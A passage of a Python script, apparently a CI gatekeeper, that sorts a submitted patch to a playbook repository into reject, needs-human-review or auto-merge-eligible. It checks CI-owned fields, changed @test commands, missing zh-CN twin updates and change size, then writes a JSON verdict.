            reject += [f"changes CI-owned field {c}" for c in json_frozen_changes(path)]
            if tested_block_changed(path, f):
                human.append(f"{path}: changes a command inside an @test block (runs on lab machines)")
        r_, h_ = content_checks(path, f, domains if apply else None, known if apply else None)
        reject += r_
        human += h_
        twin = zh_twin(path)
        if twin and path.endswith(".md") and twin not in files:
            human.append(f"{path}: its zh-CN twin {twin} was not updated")

    if len(files) > MAX_FILES or changed_lines > MAX_LINES:
        human.append(f"large change: {len(files)} files, {changed_lines} lines (auto-merge limit {MAX_FILES}/{MAX_LINES})")
    if apply and not reject:
        r_, h_ = run_validators()
        reject += r_
        human += h_

    status = "reject" if reject else ("needs_human" if human else "eligible")
    return {
        "status": status,
        "reasons": reject,
        "human": sorted(set(human)),
        "files": sorted(files),
        "playbooks": sorted({p for p in map(playbook_of, files) if p}),
        "changed_lines": changed_lines,
    }


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--patch", type=Path, required=True)
    ap.add_argument("--out", type=Path, required=True)
    args = ap.parse_args()
    patch = args.patch.read_text(encoding="utf-8") if args.patch.exists() else ""
    verdict = evaluate(patch)
    args.out.write_text(json.dumps(verdict, indent=2), encoding="utf-8")
    print(json.dumps(verdict, indent=2))
    return 0


if __name__ == "__main__":
    sys.exit(main())
